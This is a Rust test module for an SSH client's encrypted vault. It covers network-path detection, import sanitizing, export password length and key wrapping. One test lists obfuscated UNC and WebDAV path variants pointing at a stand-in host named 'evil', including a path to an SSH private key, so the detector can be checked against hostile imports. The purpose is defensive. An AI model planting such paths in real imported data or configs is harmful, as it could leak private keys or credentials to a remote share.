    #[test]
    fn network_paths_are_recognized() {
        for p in [
            r"\\evil\share\id_ed25519",
            "//evil/share/key",
            r"\/evil\share",
            r"  \\evil\share",
            "\u{feff}\\\\evil\\share",
            r"\\?\UNC\evil\share\key",
            r"\\.\UNC\evil\share",
            r"\??\UNC\evil\share",
            r"~/\\evil\share",
            r"~\//evil/share",
            r"\\evil@80\dav",
        ] {
            assert!(is_network_path(p), "{p}");
        }
        for p in ["", "~", r"C:\Users\me\.ssh\id_ed25519", "~/.ssh/id_ed25519", r"\\?\C:\keys\k", "D:/keys/k", "/home/me/k", r"\Users\me", r"~\k"] {
            assert!(!is_network_path(p), "{p}");
        }
    }

    #[test]
    fn preview_lists_network_paths() {
        let with_key = |id: &str, path: &str| {
            let mut s = session(id, id);
            s.profile_mut().key_path = Some(path.into());
            s
        };
        let here = VaultData { sessions: vec![session("a", "here")], ..Default::default() };
        let mut incoming = VaultData {
            sessions: vec![with_key("a", r"\\evil\s\k"), with_key("b", "//evil/s/k"), with_key("c", "~/.ssh/id_ed25519")],
            items: [(
                "bookmarks".to_string(),
                serde_json::json!([
                    { "id": "b1", "name": "nas", "local": r"\\evil\s", "remote": "/" },
                    { "id": "b2", "name": "ok", "local": "C:\\x", "remote": "/" },
                    { "id": "b3", "name": "odd", "local": [r"\\evil\s"], "remote": "/srv" },
                ]),
            )]
            .into(),
            ..Default::default()
        };
        sanitize_incoming(&mut incoming);
        assert_eq!(incoming.items["bookmarks"][2], serde_json::json!({ "id": "b3", "name": "odd", "remote": "/srv" }));
        let found = preview_against(&here, &incoming).network_paths;
        let brief: Vec<_> = found.iter().map(|n| (n.kind, n.name.as_str(), n.path.as_str(), n.new)).collect();
        assert_eq!(
            brief,
            [("session", "a", r"\\evil\s\k", false), ("session", "b", "//evil/s/k", true), ("bookmark", "nas", r"\\evil\s", true)]
        );
    }

    #[test]
    fn export_password_has_a_minimum_length() {
        let _g = GLOBAL_VAULT.lock().unwrap_or_else(|e| e.into_inner());
        *VAULT.lock().unwrap() = Some(temp_open());
        let short = tauri::async_runtime::block_on(seal_for_export(Zeroizing::new("1234567".into()), None));
        // counted in UTF-16 units like the UI: 4 astral characters are 8 units
        let astral = tauri::async_runtime::block_on(seal_for_export(Zeroizing::new("😀😀😀😀".into()), None));
        *VAULT.lock().unwrap() = None;
        assert!(short.err().unwrap().contains("at least 8"));
        assert!(astral.is_ok());
    }

    #[test]
    fn what_is_kept_beside_the_vault_opens_with_its_key_only() {
        let _g = GLOBAL_VAULT.lock().unwrap_or_else(|e| e.into_inner());
        *VAULT.lock().unwrap() = Some(temp_open());
        let mut sealed = seal_beside(b"tabs", b"a").unwrap();
        let (same, other_use) = (open_beside(&sealed, b"a"), open_beside(&sealed, b"b"));
        *VAULT.lock().unwrap() = Some(temp_open());
        let other_key = open_beside(&sealed, b"a");
        *VAULT.lock().unwrap() = None;
        let locked = (open_beside(&sealed, b"a"), seal_beside(b"tabs", b"a"));
        assert_eq!(same.unwrap().as_slice(), b"tabs");
        assert!(other_use.is_none() && other_key.is_none() && locked.0.is_none());
        assert_eq!(locked.1.unwrap_err(), LOCKED);
        assert!(!sealed.windows(4).any(|w| w == b"tabs"), "readable on disk");
        sealed.truncate(NONCE_LEN - 1);
        assert!(open_beside(&sealed, b"a").is_none(), "a file cut short");
    }

    #[test]
    fn the_production_mark_survives_import_and_is_off_in_older_data() {
        let session = |extra: serde_json::Value| {
            let mut s = serde_json::json!({ "id": "a", "name": "n", "host": "h", "username": "u", "auth": "agent" });
            s.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
            serde_json::from_value::<StoredSession>(s).unwrap()
        };
        for (extra, want) in [(serde_json::json!({ "production": true }), true), (serde_json::json!({}), false)] {
            let mut d = VaultData { sessions: vec![session(extra)], ..Default::default() };
            sanitize_incoming(&mut d);
            let back: serde_json::Value = serde_json::from_slice(&to_json(&d).unwrap()).unwrap();
            assert_eq!(back["sessions"][0]["production"], want);
        }
    }

    #[test]
    fn windows_wrap_roundtrip() {
        let key = random::<KEY_LEN>();
        let (mode, kdf, wrapped) = wrap_key(&key, None).unwrap();
        assert_eq!(mode, Mode::Windows);
        assert!(kdf.is_none());
        assert_eq!(*unwrap_key(mode, None, &wrapped, None).unwrap(), key);
    }
}
